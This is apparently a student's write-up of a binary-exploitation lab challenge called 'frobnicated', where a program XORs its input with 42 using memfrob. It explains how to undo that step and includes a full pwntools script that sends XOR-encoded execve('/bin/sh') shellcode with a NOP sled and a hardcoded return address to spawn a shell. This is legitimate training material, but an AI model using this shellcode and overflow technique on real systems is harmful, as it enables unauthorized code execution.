## Description
So following the readme, we see that the memfrob function just XOR's a region of memory with 42 as a weak obfuscation technique. I opened the program in ghidra and also observed it has the same exact behavior as the previous `jmp-to-stack` challenge. I'm assuming it's applying memfrob function to the user input in order to prevent it from directly injecting plain shellcode. But as we know, if we have `b = a ^ 42`, then we can reverse the operation by xoring by 42 again, e.g `a = b ^ 42 = a ^ 42 ^ 42`. So if we just xor the payload from the last exploit by 42, it will cancel out the frobnication and result in our shellcode in its pristine untampered state, and we can execute it. Only consideration is to ensure that the shellcode did not contain any null bytes since memfrob uses strlen in order to get the length of the input, but the existing shellcode did not have any null bytes so it didn't need anything new apart from the 42 xoring. 
  
## Exploit

```
#!/usr/bin/env python3

from pwn import *

context.update(arch='i386', os='linux')

shellcode = '''
    /* execve(path='/bin///sh', argv=['sh'], envp=0) */
    /* push '/bin///sh\x00' */
    push 0x68
    push 0x732f2f2f
    push 0x6e69622f
    mov ebx, esp
    /* push argument array ['sh\x00'] */
    /* push 'sh\x00\x00' */
    push 0x1010101
    xor dword ptr [esp], 0x1016972
    xor ecx, ecx
    push ecx /* null terminate */
    push 4
    pop ecx
    add ecx, esp
    push ecx /* 'sh\x00' */
    mov ecx, esp
    xor edx, edx
    /* call execve() */
    push 0x4b /* 0xb */
    pop eax
    xor eax, 0x40
    int 0x80
'''

payload  = cyclic(length=48)
payload += b'\x90'*48
payload += asm(shellcode)
payload += b'\x90'*117
payload += p32(0xdeadbeef)
payload += p32(0xffffdc0a) #0xffffd3e5
print(f"[*] Payload (execve /bin/sh): ")
print(payload)

payload = bytes(b ^ 42 for b in payload)
print(f"[*] Frobnicated payload")
print(payload) 

import os 
env = dict(os.environ)
env = {}
p = process(['/home/lab03/frobnicated/target', payload], env=env)
#gdb.attach(p, gdbscript='init-pwndbg')
#p = gdb.debug(['/home/lab03/frobnicated/target', payload], gdbscript='init-pwndbg', env=env)
p.interactive()
```
